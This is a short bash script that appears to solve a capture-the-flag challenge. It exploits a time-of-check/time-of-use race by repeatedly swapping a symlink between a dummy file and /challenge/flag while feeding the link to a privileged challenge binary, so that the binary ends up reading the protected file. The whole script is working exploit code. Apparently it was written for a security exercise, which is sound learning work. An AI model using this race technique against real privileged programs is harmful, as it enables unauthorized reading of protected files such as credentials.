#!/bin/bash

touch helper

challenge_executable="/challenge/challenge"
target_file="/challenge/flag"
temp_link="flag_link"

while true; do
    ln -sf helper "$temp_link"
    
    (echo "$temp_link" | $challenge_executable & ln -sf "$target_file" "$temp_link") | grep "SSof" && break
done

rm helper